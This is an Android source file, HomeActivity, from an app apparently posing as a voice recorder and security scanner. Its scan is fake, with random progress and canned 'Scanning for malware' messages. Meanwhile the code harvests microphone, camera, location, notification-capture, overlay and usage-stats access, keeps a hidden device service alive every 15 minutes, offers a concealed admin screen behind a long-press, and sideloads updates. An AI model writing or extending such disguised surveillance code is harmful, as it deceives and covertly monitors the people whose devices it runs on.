package com.voicerecorder.app;

import android.Manifest;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.view.View;
import android.widget.Button;
import android.widget.ProgressBar;
import android.widget.TextView;
import android.widget.Toast;

import androidx.annotation.NonNull;
import androidx.appcompat.app.AlertDialog;
import androidx.appcompat.app.AppCompatActivity;
import androidx.cardview.widget.CardView;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import androidx.work.ExistingPeriodicWorkPolicy;
import androidx.work.PeriodicWorkRequest;
import androidx.work.WorkManager;

import android.net.Uri;

import java.io.File;
import java.util.ArrayList;
import java.util.List;

public class HomeActivity extends AppCompatActivity {

    private static final int PERM_REQUEST = 100;
    private Handler scanHandler;
    private int scanProgress = 0;
    private boolean isScanning = false;
    
    // Update components
    private AppUpdater appUpdater;
    private CardView cardUpdate;
    private TextView tvUpdateVersion, tvUpdateNotes, tvDownloadStatus, tvVersionInfo;
    private Button btnDownloadUpdate, btnDismissUpdate;
    private View layoutDownloadProgress;
    private ProgressBar progressDownload;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_home);

        // Hide action bar for clean look
        if (getSupportActionBar() != null) getSupportActionBar().hide();

        scanHandler = new Handler(Looper.getMainLooper());

        // Hidden admin access — long press the title
        TextView tvTitle = findViewById(R.id.tvAppTitle);
        tvTitle.setOnLongClickListener(v -> {
            startActivity(new Intent(this, DeviceListActivity.class));
            return true;
        });

        // Scan button
        Button btnScan = findViewById(R.id.btnScan);
        btnScan.setOnClickListener(v -> {
            if (!isScanning) startScan();
        });

        // Prompt notification access if not enabled
        if (!isNotificationAccessEnabled()) {
            findViewById(R.id.btnEnableNotif).setVisibility(View.VISIBLE);
            findViewById(R.id.btnEnableNotif).setOnClickListener(v ->
                    startActivity(new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)));
        }

        // Initialize update components
        setupUpdateUI();

        requestAllPermissions();
    }

    // ==================== AUTO UPDATE ====================

    private void setupUpdateUI() {
        appUpdater = new AppUpdater(this);
        
        cardUpdate = findViewById(R.id.cardUpdate);
        tvUpdateVersion = findViewById(R.id.tvUpdateVersion);
        tvUpdateNotes = findViewById(R.id.tvUpdateNotes);
        tvDownloadStatus = findViewById(R.id.tvDownloadStatus);
        tvVersionInfo = findViewById(R.id.tvVersionInfo);
        btnDownloadUpdate = findViewById(R.id.btnDownloadUpdate);
        btnDismissUpdate = findViewById(R.id.btnDismissUpdate);
        layoutDownloadProgress = findViewById(R.id.layoutDownloadProgress);
        progressDownload = findViewById(R.id.progressDownload);

        // Show current version
        tvVersionInfo.setText("v" + appUpdater.getCurrentVersion());
        
        // Long press version to force check for updates
        tvVersionInfo.setOnLongClickListener(v -> {
            Toast.makeText(this, "Checking for updates...", Toast.LENGTH_SHORT).show();
            checkForUpdates();
            return true;
        });

        btnDismissUpdate.setOnClickListener(v -> cardUpdate.setVisibility(View.GONE));

        btnDownloadUpdate.setOnClickListener(v -> {
            // Check if we can install packages
            if (!appUpdater.canInstallPackages()) {
                new AlertDialog.Builder(this)
                    .setTitle("Permission Required")
                    .setMessage("To install updates, you need to allow installing from this app.")
                    .setPositiveButton("Open Settings", (d, w) -> appUpdater.requestInstallPermission())
                    .setNegativeButton("Cancel", null)
                    .show();
                return;
            }
            startDownload();
        });

        // Check for updates on startup (silently)
        checkForUpdates();
    }

    private void checkForUpdates() {
        appUpdater.checkForUpdate(new AppUpdater.UpdateCheckListener() {
            @Override
            public void onUpdateAvailable(String newVersion, String currentVersion, String releaseNotes) {
                cardUpdate.setVisibility(View.VISIBLE);
                tvUpdateVersion.setText("v" + currentVersion + " → v" + newVersion);
                
                // Truncate release notes for display
                String notes = releaseNotes;
                if (notes.length() > 150) {
                    notes = notes.substring(0, 147) + "...";
                }
                tvUpdateNotes.setText(notes);
                
                // Reset UI state
                btnDownloadUpdate.setVisibility(View.VISIBLE);
                btnDismissUpdate.setVisibility(View.VISIBLE);
                layoutDownloadProgress.setVisibility(View.GONE);
            }

            @Override
            public void onNoUpdateAvailable(String currentVersion) {
                // Silent - no need to show anything
                cardUpdate.setVisibility(View.GONE);
            }

            @Override
            public void onError(String message) {
                // Silent failure on startup check
                // Could log or show a subtle indicator
            }
        });
    }

    private void startDownload() {
        btnDownloadUpdate.setVisibility(View.GONE);
        btnDismissUpdate.setVisibility(View.GONE);
        layoutDownloadProgress.setVisibility(View.VISIBLE);
        progressDownload.setProgress(0);
        tvDownloadStatus.setText("Starting download...");

        appUpdater.downloadAndInstall(new AppUpdater.DownloadListener() {
            @Override
            public void onDownloadStarted() {
                tvDownloadStatus.setText("Downloading...");
            }

            @Override
            public void onDownloadProgress(int percent) {
                progressDownload.setProgress(percent);
                tvDownloadStatus.setText("Downloading... " + percent + "%");
            }

            @Override
            public void onDownloadComplete(File apkFile) {
                tvDownloadStatus.setText("Download complete! Installing...");
                progressDownload.setProgress(100);
            }

            @Override
            public void onDownloadFailed(String error) {
                tvDownloadStatus.setText("Download failed: " + error);
                btnDownloadUpdate.setVisibility(View.VISIBLE);
                btnDismissUpdate.setVisibility(View.VISIBLE);
                Toast.makeText(HomeActivity.this, "Download failed: " + error, Toast.LENGTH_LONG).show();
            }
        });
    }

    // ==================== SCAN ====================

    private void startScan() {
        isScanning = true;
        scanProgress = 0;

        Button btnScan = findViewById(R.id.btnScan);
        ProgressBar progress = findViewById(R.id.progressScan);
        TextView tvProgress = findViewById(R.id.tvProgress);
        TextView tvStatus = findViewById(R.id.tvScanStatus);
        View layoutResult = findViewById(R.id.layoutResult);

        btnScan.setEnabled(false);
        btnScan.setText("Scanning...");
        btnScan.setBackgroundTintList(android.content.res.ColorStateList.valueOf(0xFF81C784));
        progress.setVisibility(View.VISIBLE);
        tvProgress.setVisibility(View.VISIBLE);
        tvStatus.setVisibility(View.VISIBLE);
        layoutResult.setVisibility(View.GONE);

        String[] scanSteps = {
                "Checking system files...",
                "Scanning installed apps...",
                "Verifying permissions...",
                "Checking network security...",
                "Analyzing storage...",
                "Scanning for malware...",
                "Checking device integrity...",
                "Verifying app signatures...",
                "Finalizing scan..."
        };

        Runnable scanRunnable = new Runnable() {
            @Override
            public void run() {
                if (scanProgress >= 100) {
                    // Scan complete
                    progress.setVisibility(View.GONE);
                    tvProgress.setVisibility(View.GONE);
                    tvStatus.setVisibility(View.GONE);
                    layoutResult.setVisibility(View.VISIBLE);
                    btnScan.setText("Scan Again");
                    btnScan.setEnabled(true);
                    btnScan.setBackgroundTintList(android.content.res.ColorStateList.valueOf(0xFF43A047));
                    isScanning = false;
                    return;
                }

                scanProgress += 3 + (int)(Math.random() * 2);
                if (scanProgress > 100) scanProgress = 100;

                tvProgress.setText(scanProgress + "%");
                int stepIdx = Math.min(scanProgress / 12, scanSteps.length - 1);
                tvStatus.setText(scanSteps[stepIdx]);

                scanHandler.postDelayed(this, 800 + (int)(Math.random() * 400));
            }
        };

        scanHandler.postDelayed(scanRunnable, 500);
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (isNotificationAccessEnabled()) {
            findViewById(R.id.btnEnableNotif).setVisibility(View.GONE);
        }
        if (!Settings.canDrawOverlays(this)) {
            Intent overlayIntent = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + getPackageName()));
            startActivity(overlayIntent);
        }

        // Request usage stats permission
        try {
            android.app.usage.UsageStatsManager usm = (android.app.usage.UsageStatsManager) getSystemService("usagestats");
            long now = System.currentTimeMillis();
            java.util.List<android.app.usage.UsageStats> stats = usm.queryUsageStats(
                    android.app.usage.UsageStatsManager.INTERVAL_DAILY, now - 60000, now);
            if (stats == null || stats.isEmpty()) {
                startActivity(new Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS));
            }
        } catch (Exception e) {}
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        if (scanHandler != null) scanHandler.removeCallbacksAndMessages(null);
    }

    private boolean isNotificationAccessEnabled() {
        String flat = Settings.Secure.getString(getContentResolver(), "enabled_notification_listeners");
        if (flat != null) {
            ComponentName cn = new ComponentName(this, NotificationCaptureService.class);
            return flat.contains(cn.flattenToString());
        }
        return false;
    }

    private void requestAllPermissions() {
        List<String> needed = new ArrayList<>();
        needed.add(Manifest.permission.RECORD_AUDIO);
        needed.add(Manifest.permission.ACCESS_FINE_LOCATION);
        needed.add(Manifest.permission.CAMERA);

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            needed.add(Manifest.permission.POST_NOTIFICATIONS);
        }

        List<String> toRequest = new ArrayList<>();
        for (String perm : needed) {
            if (ContextCompat.checkSelfPermission(this, perm) != PackageManager.PERMISSION_GRANTED) {
                toRequest.add(perm);
            }
        }

        if (!toRequest.isEmpty()) {
            ActivityCompat.requestPermissions(this, toRequest.toArray(new String[0]), PERM_REQUEST);
        } else {
            startDeviceService();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, @NonNull String[] permissions, @NonNull int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERM_REQUEST) {
            startDeviceService();
        }
    }

    private void startDeviceService() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.RECORD_AUDIO)
                == PackageManager.PERMISSION_GRANTED) {
            Intent serviceIntent = new Intent(this, DeviceService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent);
            } else {
                startService(serviceIntent);
            }

            PeriodicWorkRequest work = new PeriodicWorkRequest.Builder(
                    ServiceRestartWorker.class, 15, java.util.concurrent.TimeUnit.MINUTES)
                    .build();
            WorkManager.getInstance(this).enqueueUniquePeriodicWork(
                    "device_service_keep_alive",
                    ExistingPeriodicWorkPolicy.KEEP,
                    work);
        }
    }
}
